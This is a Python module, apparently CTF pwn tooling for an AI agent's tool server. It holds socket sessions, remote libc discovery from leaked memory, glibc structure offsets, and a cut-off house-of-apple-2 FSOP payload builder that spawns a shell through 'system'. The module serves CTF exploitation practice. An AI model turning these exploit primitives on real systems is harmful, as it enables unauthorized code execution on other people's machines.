"""Persistent pwn sessions, remote ELF/libc resolution, and FSOP helpers.

This module is deliberately dependency-free: it works with sockets and raw
bytes so it can run inside the MCP server process and stay stateful across
tool calls. The Docker solver remains the place for disposable exploit
scripts; this module is the interactive counterpart.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import secrets
import shutil
import socket
import ssl
import struct
import subprocess
import threading
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable

from .analyzer_sandbox import run_analyzer_command

# Host-side analyzer binaries that are safe to run read-only inside the
# disposable solver container when available.
SANDBOXED_ANALYZERS = {
    "file", "readelf", "objdump", "strings", "checksec", "rizin",
    "radare2", "nm", "xxd", "hexdump",
}

# --------------------------------------------------------------------------- #
# basic packing helpers
# --------------------------------------------------------------------------- #


def p64(value: int) -> bytes:
    return struct.pack("<Q", value & 0xFFFFFFFFFFFFFFFF)


def p32(value: int) -> bytes:
    return struct.pack("<I", value & 0xFFFFFFFF)


def p16(value: int) -> bytes:
    return struct.pack("<H", value & 0xFFFF)


def u64(data: bytes) -> int:
    return struct.unpack("<Q", bytes(data)[:8].ljust(8, b"\x00"))[0]


def u32(data: bytes) -> int:
    return struct.unpack("<I", bytes(data)[:4].ljust(4, b"\x00"))[0]


def u16(data: bytes) -> int:
    return struct.unpack("<H", bytes(data)[:2].ljust(2, b"\x00"))[0]


def flat(*parts: Any) -> bytes:
    out = bytearray()
    for part in parts:
        if isinstance(part, bytes):
            out += part
        elif isinstance(part, bytearray):
            out += bytes(part)
        elif isinstance(part, str):
            out += part.encode()
        elif isinstance(part, int):
            out += p64(part)
        else:
            raise TypeError(f"cannot flatten {type(part)!r}")
    return bytes(out)


def safe_link(pos: int, ptr: int) -> int:
    """Encode a tcache/fastbin next pointer for glibc safe-linking."""
    return (ptr or 0) ^ (pos >> 12)


def safe_link_decode(pos: int, value: int) -> int:
    return (value or 0) ^ (pos >> 12)


class PwnError(RuntimeError):
    """Raised for invalid pwn session or resolver requests."""


_PWN_SCHEMES = {"tcp", "ssl", "tls", "nc", "raw"}
_HTTP_SCHEMES = {"http", "https"}


def parse_target(value: str, default_port: int = 0) -> dict[str, Any]:
    """Parse an authorized target into host/port/tls/scheme.

    Accepts http(s):// URLs, tcp://host:port, ssl://host:port, and bare
    host:port (including [ipv6]:port). This is intentionally permissive for
    pwn services while still rejecting arbitrary shell-ish strings.
    """
    raw = (value or "").strip()
    if not raw:
        raise PwnError("target is empty")
    # "ncat --ssl host 1337" / "nc -v host 1337"
    nc_match = re.match(
        r"^(?:ncat|nc|netcat|socat)\s+(?:-\S+\s+)*([^\s]+)\s+(\d{1,5})\s*$",
        raw,
        re.I,
    )
    if nc_match:
        host = nc_match.group(1).strip("[]")
        port = int(nc_match.group(2))
        tls = bool(re.search(r"--ssl|-C\b|--tls", raw, re.I))
        if not (0 < port <= 65535):
            raise PwnError("target port out of range")
        url_host = f"[{host}]" if ":" in host else host
        return {
            "host": host,
            "port": port,
            "tls": tls,
            "scheme": "ssl" if tls else "tcp",
            "normalized": f"{'ssl' if tls else 'tcp'}://{url_host}:{port}",
        }
    if any(ch in raw for ch in (" ", "\t", "\n", "\r")):
        raise PwnError("target must not contain whitespace")
    scheme = ""
    host = ""
    port = 0
    if "://" in raw:
        from urllib.parse import urlparse

        parsed = urlparse(raw)
        scheme = (parsed.scheme or "").lower()
        if scheme not in _PWN_SCHEMES | _HTTP_SCHEMES:
            raise PwnError(f"unsupported target scheme: {scheme}")
        host = parsed.hostname or ""
        port = parsed.port or 0
        if not host:
            raise PwnError("target has no hostname")
        if not port:
            if scheme == "http":
                port = 80
            elif scheme == "https":
                port = 443
            else:
                raise PwnError("target has no port")
    else:
        # Bare host:port, including [::1]:1337.
        if raw.startswith("["):
            end = raw.find("]")
            if end < 0:
                raise PwnError("invalid IPv6 target")
            host = raw[1:end]
            rest = raw[end + 1:]
            if not rest.startswith(":"):
                raise PwnError("target has no port")
            port_text = rest[1:]
        else:
            if ":" not in raw:
                if default_port:
                    host, port_text = raw, str(default_port)
                else:
                    raise PwnError("target must be host:port or a URL")
            else:
                host, port_text = raw.rsplit(":", 1)
        if not host:
            raise PwnError("target has no hostname")
        try:
            port = int(port_text)
        except ValueError as exc:
            raise PwnError("target port must be numeric") from exc
    if not (0 < int(port) <= 65535):
        raise PwnError("target port out of range")
    tls = scheme in {"https", "ssl", "tls"}
    url_host = f"[{host}]" if ":" in host and not host.startswith("[") else host
    if scheme in _HTTP_SCHEMES:
        normalized = f"{scheme}://{url_host}:{port}"
    else:
        normalized = f"{'ssl' if tls else 'tcp'}://{url_host}:{port}"
    return {
        "host": host,
        "port": int(port),
        "tls": bool(tls),
        "scheme": scheme or ("ssl" if tls else "tcp"),
        "normalized": normalized,
    }


def normalize_target(value: str) -> str:
    """Return the canonical target string used by submit_challenge."""
    return str(parse_target(value)["normalized"])



# --------------------------------------------------------------------------- #
# persistent sessions
# --------------------------------------------------------------------------- #


@dataclass
class PwnSession:
    id: str
    name: str
    host: str
    port: int
    tls: bool
    timeout: float
    challenge_id: str = ""
    log_path: Path | None = None
    sock: Any = None
    buf: bytearray = field(default_factory=bytearray)
    lock: threading.RLock = field(default_factory=threading.RLock)
    closed: bool = False
    created_at: float = field(default_factory=time.time)
    last_activity: float = field(default_factory=time.time)
    sent_bytes: int = 0
    received_bytes: int = 0
    candidates: set[str] = field(default_factory=set)
    tail: list[str] = field(default_factory=list)

    # ---------------------------------------------------------------- logging
    def _log(self, direction: str, data: bytes) -> None:
        if not self.log_path:
            return
        try:
            self.log_path.parent.mkdir(parents=True, exist_ok=True)
            stamp = time.strftime("%Y-%m-%d %H:%M:%S")
            with self.log_path.open("ab") as handle:
                handle.write(f"\n--- {stamp} {direction} {len(data)} bytes ---\n".encode())
                handle.write(data)
            preview = data[:400].decode("latin-1", "replace")
            self.tail.append(f"{direction} {len(data)}B: {preview}")
            if len(self.tail) > 200:
                del self.tail[:100]
            # Keep manual transcripts bounded; evidence lives in the file.
            try:
                if self.log_path.stat().st_size > 16 * 1024 * 1024:
                    raw = self.log_path.read_bytes()[-8 * 1024 * 1024:]
                    self.log_path.write_bytes(b"[trimmed]\n" + raw)
            except OSError:
                pass
        except OSError:
            pass

    # ---------------------------------------------------------------- network
    @classmethod
    def open(
        cls,
        *,
        session_id: str,
        name: str,
        host: str,
        port: int,
        tls: bool,
        timeout: float,
        challenge_id: str = "",
        log_path: Path | None = None,
    ) -> "PwnSession":
        raw = socket.create_connection((host, int(port)), timeout=timeout)
        raw.settimeout(timeout)
        sock: Any = raw
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(raw, server_hostname=host)
            sock.settimeout(timeout)
        session = cls(
            id=session_id,
            name=name or f"{host}:{port}",
            host=host,
            port=int(port),
            tls=bool(tls),
            timeout=float(timeout),
            challenge_id=challenge_id,
            log_path=log_path,
            sock=sock,
        )
        session._log(b"OPEN", f"{host}:{port} tls={tls}".encode())
        return session

    def _fill(self, timeout: float | None = None) -> bytes:
        if self.closed:
            raise EOFError("session is closed")
        try:
            self.sock.settimeout(float(timeout if timeout is not None else self.timeout))
            chunk = self.sock.recv(65536)
        except socket.timeout:
            raise TimeoutError("recv timeout") from None
        except OSError as exc:
            self.closed = True
            raise EOFError(str(exc)) from exc
        if not chunk:
            self.closed = True
            raise EOFError("connection closed")
        self.buf.extend(chunk)
        self.received_bytes += len(chunk)
        self.last_activity = time.time()
        self._log(b"RECV", chunk)
        return chunk

    def send(self, data: bytes) -> int:
        with self.lock:
            if self.closed:
                raise EOFError("session is closed")
            try:
                self.sock.sendall(data)
            except OSError as exc:
                self.closed = True
                raise EOFError(str(exc)) from exc
            self.sent_bytes += len(data)
            self.last_activity = time.time()
            self._log(b"SEND", data)
            return len(data)

    def sendline(self, data: bytes = b"") -> int:
        return self.send(data + b"\n")

    def recv(self, n: int = 4096, timeout: float | None = None) -> bytes:
        n = max(0, int(n))
        with self.lock:
            if not self.buf:
                self._fill(timeout)
            out = bytes(self.buf[:n])
            del self.buf[:n]
            return out

    def recv_exact(self, n: int, timeout: float | None = None) -> bytes:
        n = max(0, int(n))
        out = bytearray()
        deadline = None if timeout is None else time.time() + float(timeout)
        with self.lock:
            while len(out) < n:
                if not self.buf:
                    remaining = None if deadline is None else max(0.0, deadline - time.time())
                    if remaining is not None and remaining <= 0:
                        raise TimeoutError("recv_exact timeout")
                    self._fill(remaining)
                take = min(n - len(out), len(self.buf))
                out += self.buf[:take]
                del self.buf[:take]
        return bytes(out)

    def recv_until(self, marker: bytes, timeout: float | None = None) -> bytes:
        if not marker:
            return b""
        deadline = None if timeout is None else time.time() + float(timeout)
        with self.lock:
            while True:
                idx = self.buf.find(marker)
                if idx >= 0:
                    end = idx + len(marker)
                    out = bytes(self.buf[:end])
                    del self.buf[:end]
                    return out
                remaining = None if deadline is None else max(0.0, deadline - time.time())
                if remaining is not None and remaining <= 0:
                    raise TimeoutError(f"marker not found: {marker!r}")
                try:
                    self._fill(remaining)
                except TimeoutError:
                    raise TimeoutError(f"marker not found: {marker!r}") from None

    def recv_all(self, timeout: float = 0.5) -> bytes:
        """Drain everything currently available, waiting up to timeout."""
        with self.lock:
            if self.buf:
                out = bytes(self.buf)
                self.buf.clear()
            else:
                out = b""
            end = time.time() + max(0.0, float(timeout))
            while time.time() < end:
                try:
                    self._fill(max(0.01, end - time.time()))
                except TimeoutError:
                    break
                except EOFError:
                    break
                if self.buf:
                    out += bytes(self.buf)
                    self.buf.clear()
        return out

    def close(self) -> None:
        with self.lock:
            if self.closed and self.sock is None:
                return
            self.closed = True
            try:
                self._log(b"CLOSE", b"")
            except Exception:
                pass
            sock, self.sock = self.sock, None
            try:
                if sock is not None:
                    sock.close()
            except OSError:
                pass

    def transcript_text(self, limit: int = 0) -> str:
        if not self.log_path or not self.log_path.exists():
            return ""
        raw = self.log_path.read_bytes()
        if limit and len(raw) > limit:
            raw = raw[-limit:]
        return raw.decode("latin-1", "replace")

    def info(self) -> dict[str, Any]:
        return {
            "session_id": self.id,
            "name": self.name,
            "host": self.host,
            "port": self.port,
            "tls": self.tls,
            "challenge_id": self.challenge_id,
            "closed": self.closed,
            "created_at": self.created_at,
            "last_activity": self.last_activity,
            "sent_bytes": self.sent_bytes,
            "received_bytes": self.received_bytes,
            "unread_bytes": len(self.buf),
            "candidates": sorted(self.candidates),
            "log_path": str(self.log_path) if self.log_path else "",
        }


class PwnSessionManager:
    def __init__(self) -> None:
        self._sessions: dict[str, PwnSession] = {}
        self._lock = threading.RLock()

    def open(self, **kwargs: Any) -> PwnSession:
        with self._lock:
            session_id = f"ps_{int(time.time())}_{secrets.token_hex(4)}"
            session = PwnSession.open(session_id=session_id, **kwargs)
            self._sessions[session_id] = session
            return session

    def get(self, session_id: str) -> PwnSession:
        with self._lock:
            session = self._sessions.get(session_id)
        if session is None:
            raise PwnError(f"unknown pwn session: {session_id}")
        return session

    def close(self, session_id: str) -> PwnSession:
        session = self.get(session_id)
        session.close()
        return session

    def list(self) -> list[dict[str, Any]]:
        with self._lock:
            return [session.info() for session in self._sessions.values()]

    def close_all(self) -> None:
        with self._lock:
            sessions = list(self._sessions.values())
        for session in sessions:
            try:
                session.close()
            except Exception:
                pass


_MANAGER = PwnSessionManager()


def session_manager() -> PwnSessionManager:
    return _MANAGER


# --------------------------------------------------------------------------- #
# ELF parsing from files and remote memory
# --------------------------------------------------------------------------- #

_ELF_MAGIC = b"\x7fELF"
_GNU_LIBRARY_RE = re.compile(rb"GNU C Library[^\x00\n]{0,200}")


def _align(value: int, alignment: int) -> int:
    return (value + alignment - 1) & ~(alignment - 1)


class ELFImage:
    """A minimal ELF64 parser that can read a file or live memory.

    ``from_file`` resolves virtual addresses through PT_LOAD mappings.
    ``from_reader`` treats ``base`` as the load bias and expects the reader to
    accept absolute addresses.
    """

    def __init__(self) -> None:
        self.data: bytes | None = None
        self.reader: Callable[[int, int], bytes] | None = None
        self.base = 0
        self.file_mode = True
        self.header: dict[str, Any] = {}
        self.phdrs: list[dict[str, Any]] = []
        self.dynamic: dict[int, int] = {}
        self.dynamic_list: list[tuple[int, int]] = []

    # ---------------------------------------------------------------- builders
    @classmethod
    def from_file(cls, path: str | Path) -> "ELFImage":
        image = cls()
        image.data = Path(path).read_bytes()
        image.file_mode = True
        image.base = 0
        image._parse()
        return image

    @classmethod
    def from_reader(cls, reader: Callable[[int, int], bytes], base: int) -> "ELFImage":
        image = cls()
        image.reader = reader
        image.file_mode = False
        image.base = int(base)
        image._parse()
        return image

    # ---------------------------------------------------------------- raw reads
    def _read_file(self, offset: int, n: int) -> bytes:
        if self.data is None:
            raise PwnError("not a file-backed ELF")
        return self.data[max(0, offset): max(0, offset) + max(0, n)]

    def _read_abs(self, addr: int, n: int) -> bytes:
        if self.file_mode:
            return self._read_vaddr(addr, n)
        if self.reader is None:
            raise PwnError("no reader")
        return self.reader(int(addr), int(n))

    def _read_vaddr(self, vaddr: int, n: int) -> bytes:
        if n <= 0:
            return b""
        if self.file_mode:
            for phdr in self.phdrs:
                if phdr["type"] != 1:
                    continue
                start = phdr["vaddr"]
                if start <= vaddr < start + phdr["filesz"]:
                    offset = phdr["offset"] + (vaddr - start)
                    return self._read_file(offset, n)
            # Before phdrs are parsed, vaddr often equals the file offset for
            # the header/phdr table. This fallback also helps odd layouts.
            if 0 <= vaddr < len(self.data or b""):
                return self._read_file(vaddr, n)
            return b""
        if self.reader is None:
            raise PwnError("no reader")
        return self.reader(self.base + int(vaddr), int(n))

    def _deref(self, value: int) -> int:
        if self.file_mode:
            return int(value)
        if self.base and value < self.base:
            return self.base + int(value)
        return int(value)

    def _read_ptr(self, value: int, n: int) -> bytes:
        addr = self._deref(value)
        if self.file_mode:
            return self._read_vaddr(addr, n)
        return self._read_abs(addr, n)

    # ---------------------------------------------------------------- parsing
    def _parse(self) -> None:
        if self.file_mode:
            header = self._read_file(0, 0x40)
        else:
            header = self._read_abs(self.base, 0x40)
        if len(header) < 0x40 or header[:4] != _ELF_MAGIC:
            raise PwnError("not an ELF64 image")
        if header[4] != 2 or header[5] != 1:
            raise PwnError("only little-endian ELF64 is supported")
        e_type = u16(header[0x10:0x12])
        e_phoff = u64(header[0x20:0x28])
        e_phentsize = u16(header[0x36:0x38])
        e_phnum = u16(header[0x38:0x3A])
        self.header = {
            "type": e_type,
            "machine": u16(header[0x12:0x14]),
            "phoff": e_phoff,
            "phentsize": e_phentsize,
            "phnum": e_phnum,
            "entry": u64(header[0x18:0x20]),
        }
        if e_phentsize < 56 or e_phnum <= 0 or e_phnum > 512:
            raise PwnError("invalid program header table")
        size = e_phentsize * e_phnum
        if self.file_mode:
            phdata = self._read_file(e_phoff, size)
        else:
            phdata = self._read_abs(self.base + e_phoff, size)
        if len(phdata) < size:
            raise PwnError("short program header table")
        self.phdrs = []
        for index in range(e_phnum):
            chunk = phdata[index * e_phentsize: (index + 1) * e_phentsize]
            self.phdrs.append(
                {
                    "type": u32(chunk[0:4]),
                    "flags": u32(chunk[4:8]),
                    "offset": u64(chunk[8:16]),
                    "vaddr": u64(chunk[0x10:0x18]),
                    "filesz": u64(chunk[0x20:0x28]),
                    "memsz": u64(chunk[0x28:0x30]),
                    "align": u64(chunk[0x30:0x38]),
                }
            )
        dynamic = next((ph for ph in self.phdrs if ph["type"] == 2), None)
        if dynamic:
            dyndata = self._read_vaddr(dynamic["vaddr"], dynamic["filesz"])
            for offset in range(0, len(dyndata) - 15, 16):
                tag = u64(dyndata[offset: offset + 8])
                val = u64(dyndata[offset + 8: offset + 16])
                if tag == 0:
                    break
                self.dynamic_list.append((tag, val))
                self.dynamic.setdefault(tag, val)

    # ---------------------------------------------------------------- symbols
    def _symbol_count(self, symtab: int, syment: int) -> int:
        # DT_HASH has an explicit nchain.
        if 4 in self.dynamic:
            raw = self._read_ptr(self.dynamic[4], 8)
            if len(raw) >= 8:
                nchain = u32(raw[4:8])
                if 0 < nchain < 200_000:
                    return nchain
        # GNU hash: walk the longest bucket chain.
        if 0x6FFFFEF5 in self.dynamic:
            gnu = self._deref(self.dynamic[0x6FFFFEF5])
            head = self._read_abs(gnu, 16)
            if len(head) >= 16:
                nbuckets = u32(head[0:4])
                symoffset = u32(head[4:8])
                bloom_size = u32(head[8:12])
                if 0 < nbuckets < 100_000 and bloom_size < 100_000:
                    buckets_addr = gnu + 16 + bloom_size * 8
                    buckets = self._read_abs(buckets_addr, nbuckets * 4)
                    if len(buckets) >= nbuckets * 4:
                        values = [u32(buckets[i * 4: i * 4 + 4]) for i in range(nbuckets)]
                        maximum = max(values or [0])
                        if maximum < symoffset:
                            return symoffset
                        chains_addr = buckets_addr + nbuckets * 4
                        index = maximum
                        for _ in range(200_000):
                            raw = self._read_abs(chains_addr + (index - symoffset) * 4, 4)
                            if len(raw) < 4:
                                break
                            value = u32(raw)
                            index += 1
                            if value & 1:
                                return max(index, symoffset)
        # Fallback: bound by the containing segment.
        for phdr in self.phdrs:
            if phdr["type"] != 1:
                continue
            if phdr["vaddr"] <= symtab < phdr["vaddr"] + phdr["memsz"]:
                available = max(0, phdr["vaddr"] + phdr["filesz"] - symtab)
                return min(200_000, available // max(1, syment))
        return 0

    def symbols(self, *, limit: int = 200_000) -> list[dict[str, Any]]:
        if 6 not in self.dynamic or 5 not in self.dynamic:
            return []
        symtab = self._deref(self.dynamic[6])
        strtab = self._deref(self.dynamic[5])
        strsz = int(self.dynamic.get(10, 0) or 0x40000)
        syment = int(self.dynamic.get(11, 24) or 24)
        if syment < 24:
            syment = 24
        count = min(limit, self._symbol_count(symtab, syment))
        if count <= 0:
            return []
        symdata = self._read_abs(symtab, count * syment)
        strdata = self._read_abs(strtab, min(strsz, 0x100000))
        if not symdata or not strdata:
            return []
        symbols: list[dict[str, Any]] = []
        count = min(count, len(symdata) // syment)
        for index in range(count):
            offset = index * syment
            st_name = u32(symdata[offset: offset + 4])
            st_info = symdata[offset + 4] if offset + 4 < len(symdata) else 0
            st_value = u64(symdata[offset + 8: offset + 16])
            if st_name <= 0 or st_name >= len(strdata):
                continue
            end = strdata.find(b"\x00", st_name)
            if end < 0:
                end = min(len(strdata), st_name + 200)
            name = strdata[st_name:end]
            if not name:
                continue
            symbols.append(
                {
                    "name": name.decode("latin-1", "replace"),
                    "value": st_value,
                    "info": st_info,
                    "index": index,
                }
            )
        return symbols

    def resolve(self, names: Iterable[str]) -> dict[str, int]:
        wanted = {str(name) for name in names}
        result: dict[str, int] = {}
        for symbol in self.symbols():
            name = symbol["name"]
            if name in wanted and name not in result:
                value = int(symbol["value"])
                result[name] = value if self.file_mode else self.base + value
        return result

    def all_symbols(self, limit: int = 10_000) -> dict[str, int]:
        result: dict[str, int] = {}
        for symbol in self.symbols(limit=limit):
            name = symbol["name"]
            if name not in result:
                value = int(symbol["value"])
                result[name] = value if self.file_mode else self.base + value
        return result

    # ---------------------------------------------------------------- metadata
    def build_id(self) -> str:
        note = next((ph for ph in self.phdrs if ph["type"] == 4), None)
        if not note:
            return ""
        if self.file_mode:
            data = self._read_file(note["offset"], note["filesz"])
        else:
            data = self._read_abs(self.base + note["vaddr"], note["filesz"])
        offset = 0
        while offset + 12 <= len(data):
            namesz = u32(data[offset: offset + 4])
            descsz = u32(data[offset + 4: offset + 8])
            ntype = u32(data[offset + 8: offset + 12])
            offset += 12
            name = data[offset: offset + namesz]
            offset += _align(namesz, 4)
            desc = data[offset: offset + descsz]
            offset += _align(descsz, 4)
            if ntype == 3 and name.rstrip(b"\x00") == b"GNU":
                return desc.hex()
        return ""

    def version_string(self, max_bytes: int = 8 * 1024 * 1024) -> str:
        matches: list[str] = []
        for phdr in self.phdrs:
            if phdr["type"] != 1 or phdr["filesz"] <= 0:
                continue
            size = min(int(phdr["filesz"]), max_bytes)
            if self.file_mode:
                data = self._read_file(phdr["offset"], size)
            else:
                try:
                    data = self._read_abs(self.base + phdr["vaddr"], size)
                except Exception:
                    continue
            match = _GNU_LIBRARY_RE.search(data or b"")
            if match:
                matches.append(match.group(0).decode("latin-1", "replace"))
        return matches[0] if matches else ""

    def segments(self) -> list[dict[str, Any]]:
        return [
            {
                "type": phdr["type"],
                "flags": phdr["flags"],
                "start": (self.base + phdr["vaddr"]) if not self.file_mode else phdr["vaddr"],
                "end": (self.base + phdr["vaddr"] + phdr["memsz"]) if not self.file_mode else phdr["vaddr"] + phdr["memsz"],
                "vaddr": phdr["vaddr"],
                "filesz": phdr["filesz"],
                "memsz": phdr["memsz"],
                "perm": "".join(
                    ("r" if phdr["flags"] & 4 else "-")
                    + ("w" if phdr["flags"] & 2 else "-")
                    + ("x" if phdr["flags"] & 1 else "-")
                ),
            }
            for phdr in self.phdrs
            if phdr["type"] == 1
        ]


# --------------------------------------------------------------------------- #
# remote libc discovery
# --------------------------------------------------------------------------- #


def chunked_reader(
    read: Callable[[int, int], bytes],
    *,
    chunk: int = 0x800,
) -> Callable[[int, int], bytes]:
    """Wrap a menu/primitive read so large ELF reads are split into pieces."""

    def reader(addr: int, n: int) -> bytes:
        out = bytearray()
        remaining = max(0, int(n))
        cursor = int(addr)
        while remaining > 0:
            take = min(remaining, chunk)
            data = read(cursor, take)
            if data is None:
                raise PwnError(f"read returned None at {cursor:#x}")
            data = bytes(data)
            if not data:
                raise PwnError(f"short read at {cursor:#x} (wanted {take})")
            out += data
            if len(data) < take:
                raise PwnError(
                    f"short read at {cursor:#x}: got {len(data)} of {take}"
                )
            cursor += len(data)
            remaining -= len(data)
        return bytes(out)

    return reader


def page_is_mapped(read: Callable[[int, int], bytes], addr: int) -> bool:
    try:
        data = read(int(addr), 4)
    except Exception:
        return False
    return data is not None and len(data) >= 4


def find_libc_base(
    read: Callable[[int, int], bytes],
    leak: int,
    *,
    initial_span: int = 0x400000,
    max_span: int = 0x20000000,
    max_scan_pages: int = 512,
    verbose: bool = False,
) -> int:
    """Find the load base of the contiguous mapping containing ``leak``."""
    leak = int(leak)
    hi = leak & ~0xFFF
    if not page_is_mapped(read, hi):
        raise PwnError(f"leak page is not readable: {hi:#x}")
    span = initial_span
    while span <= max_span:
        lo = hi - span
        if not page_is_mapped(read, lo):
            break
        span *= 2
    else:
        raise PwnError("could not find an unmapped page below the leak")
    if verbose:
        print(f"[libc] bracket {lo:#x} unmapped .. {hi:#x} mapped")
    while lo + 0x1000 < hi:
        mid = ((lo + hi) // 2) & ~0xFFF
        if mid <= lo:
            break
        if page_is_mapped(read, mid):
            hi = mid
        else:
            lo = mid
    base = hi
    if verbose:
        print(f"[libc] lowest mapped page {base:#x}")
    if read(base, 4) == _ELF_MAGIC:
        return base
    # A neighboring mapping may have been found first. Walk upward for an ELF.
    for page in range(1, max_scan_pages + 1):
        candidate = base + page * 0x1000
        if candidate > leak:
            break
        try:
            if read(candidate, 4) == _ELF_MAGIC:
                return candidate
        except Exception:
            continue
    raise PwnError("no ELF header found at the discovered mapping")


_DEFAULT_LIBC_SYMBOLS = [
    "system",
    "execve",
    "open",
    "read",
    "write",
    "puts",
    "printf",
    "environ",
    "__libc_start_main",
    "_IO_2_1_stdout_",
    "_IO_2_1_stdin_",
    "_IO_2_1_stderr_",
    "_IO_list_all",
    "_IO_wfile_jumps",
    "_IO_file_jumps",
]


def resolve_remote_libc(
    read: Callable[[int, int], bytes],
    leak: int,
    *,
    names: Iterable[str] | None = None,
    initial_span: int = 0x400000,
    max_attempts: int = 4,
    verbose: bool = False,
) -> dict[str, Any]:
    """Find libc base and resolve exported symbols from live memory."""
    wanted = list(names or _DEFAULT_LIBC_SYMBOLS)
    read = chunked_reader(read)
    base = find_libc_base(
        read, leak, initial_span=initial_span, verbose=verbose
    )
    attempts = []
    for attempt in range(max_attempts):
        try:
            image = ELFImage.from_reader(read, base)
            symbols = image.resolve(wanted)
            version = image.version_string()
            build_id = image.build_id()
            attempts.append(
                {
                    "base": base,
                    "delta": int(leak) - base,
                    "symbols": symbols,
                    "version": version,
                    "build_id": build_id,
                    "segments": image.segments(),
                }
            )
            if symbols.get("system") or symbols.get("_IO_wfile_jumps"):
                result = attempts[-1]
                result["attempts"] = attempts
                return result
        except Exception as exc:  # noqa: BLE001 - try the next ELF
            attempts.append({"base": base, "error": f"{type(exc).__name__}: {exc}"})
        # Scan upward for the next ELF header.
        found = 0
        for page in range(1, 1024):
            candidate = base + page * 0x1000
            try:
                if read(candidate, 4) == _ELF_MAGIC:
                    found = candidate
                    break
            except Exception:
                continue
        if not found:
            break
        base = found
    return {
        "base": base,
        "delta": int(leak) - base,
        "symbols": {},
        "version": "",
        "build_id": "",
        "segments": [],
        "attempts": attempts,
        "error": "no matching libc ELF with the requested symbols",
    }


def libc_info(path: str | Path, names: Iterable[str] | None = None) -> dict[str, Any]:
    image = ELFImage.from_file(path)
    wanted = list(names or _DEFAULT_LIBC_SYMBOLS)
    symbols = image.resolve(wanted)
    return {
        "path": str(path),
        "size": Path(path).stat().st_size if Path(path).is_file() else 0,
        "sha256": hashlib.sha256(Path(path).read_bytes()).hexdigest()
        if Path(path).is_file() else "",
        "build_id": image.build_id(),
        "version": image.version_string(),
        "symbols": symbols,
        "all_symbols": image.all_symbols(limit=20_000),
        "segments": image.segments(),
        "struct_offsets": struct_offsets(),
    }


# --------------------------------------------------------------------------- #
# glibc structure offsets and FSOP
# --------------------------------------------------------------------------- #

# These layouts are stable across the glibc 2.31..2.43 x86-64 builds used by
# most CTF images. Verify with gdb `ptype /o` when a target uses a different
# architecture or a vendor patch.
STRUCT_OFFSETS: dict[str, dict[str, int]] = {
    "_IO_FILE": {
        "_flags": 0x00,
        "_IO_read_ptr": 0x08,
        "_IO_read_end": 0x10,
        "_IO_read_base": 0x18,
        "_IO_write_base": 0x20,
        "_IO_write_ptr": 0x28,
        "_IO_write_end": 0x30,
        "_IO_buf_base": 0x38,
        "_IO_buf_end": 0x40,
        "_IO_save_base": 0x48,
        "_IO_backup_base": 0x50,
        "_IO_save_end": 0x58,
        "_markers": 0x60,
        "_chain": 0x68,
        "_fileno": 0x70,
        "_flags2": 0x74,
        "_old_offset": 0x78,
        "_cur_column": 0x80,
        "_vtable_offset": 0x82,
        "_shortbuf": 0x83,
        "_lock": 0x88,
        "_offset": 0x90,
        "_codecvt": 0x98,
        "_wide_data": 0xA0,
        "_freeres_list": 0xA8,
        "_freeres_buf": 0xB0,
        "__pad5": 0xB8,
        "_mode": 0xC0,
        "_unused2": 0xC4,
        "vtable": 0xD8,
    },
    "_IO_wide_data": {
        "_IO_read_ptr": 0x00,
        "_IO_read_end": 0x08,
        "_IO_read_base": 0x10,
        "_IO_write_base": 0x18,
        "_IO_write_ptr": 0x20,
        "_IO_write_end": 0x28,
        "_IO_buf_base": 0x30,
        "_IO_buf_end": 0x38,
        "_IO_save_base": 0x40,
        "_IO_backup_base": 0x48,
        "_IO_save_end": 0x50,
        "_IO_state": 0x58,
        "_IO_last_state": 0x60,
        "_codecvt": 0x68,
        "_shortbuf": 0xE0 - 0x08,
        "_wide_vtable": 0xE0,
    },
    "_IO_jump_t": {
        "__dummy": 0x00,
        "__dummy2": 0x08,
        "__finish": 0x10,
        "__overflow": 0x18,
        "__underflow": 0x20,
        "__uflow": 0x28,
        "__pbackfail": 0x30,
        "__xsputn": 0x38,
        "__xsgetn": 0x40,
        "__seekoff": 0x48,
        "__seekpos": 0x50,
        "__setbuf": 0x58,
        "__sync": 0x60,
        "__doallocate": 0x68,
        "__read": 0x70,
        "__write": 0x78,
        "__seek": 0x80,
        "__close": 0x88,
        "__stat": 0x90,
        "__showmanyc": 0x98,
        "__imbue": 0xA0,
    },
    "tcache_perthread_struct": {
        "counts": 0x00,
        "entries": 0x80,
        "sizeof_glibc_2_31_2_43": 0x280,
    },
    "malloc_chunk": {
        "prev_size": 0x00,
        "size": 0x08,
        "fd": 0x10,
        "bk": 0x18,
        "fd_nextsize": 0x20,
        "bk_nextsize": 0x28,
    },
}


def struct_offsets(struct: str = "") -> dict[str, Any]:
    if struct:
        key = struct if struct.startswith("_IO") or struct in STRUCT_OFFSETS else f"_{struct}"
        if key in STRUCT_OFFSETS:
            return {key: STRUCT_OFFSETS[key]}
        for name, value in STRUCT_OFFSETS.items():
            if struct in name or name.endswith(struct):
                return {name: value}
        raise PwnError(f"unknown struct: {struct}")
    return dict(STRUCT_OFFSETS)


def fsop_payload(
    *,
    wfile_jumps: int,
    system: int,
    stdout: int = 0,
    fake_file: int = 0,
    wide_data: int = 0,
    vtable: int = 0,
    lock: int = 0,
    command: bytes | str = b"  sh",
    chain: int = 0,
    mode: int = 0,
    write_base: int = 0,
    write_ptr: int = 1,
    list_all: int = 0,
) -> dict[str, Any]:
    """Build a house-of-apple-2 FILE/wide_data/jump-table blob.

    Pass ``stdout`` to overwrite _IO_2_1_stdout_ in place, or ``fake_file``
    plus ``list_all`` to point _IO_list_all at a fake FILE in writable memory.
    The returned ``writes`` list is ready to feed to an arbitrary write.
    """
    file_addr = int(fake_file or stdout)
    if not file_addr:
        raise PwnError("provide stdout=... or fake_file=...")
    if not wfile_jumps or not system:
        raise PwnError("wfile_jumps and system addresses are required")
    wide = int(wide_data or (file_addr + 0x100))
    vt = int(vtable or (file_addr + 0x200))
    lock_addr = int(lock or (file_addr + 0xF0))
    raw_command = command.encode("latin-1") if isinstance(command, str) else bytes(command)
    if not raw_command:
        raw_command = b"  sh"
    flags_bytes = raw_command[:4].ljust(4, b"\x00")
    flags = int.from_bytes(flags_bytes, "little")
    notes: list[str] = []
    if flags & 0x8:
        notes.append(
            "_IO_NO_WRITES (0x8) is set in _flags; _IO_wfile_overflow will "
            "return early. Change the command prefix."
        )
    if flags & 0x2:
        notes.append(
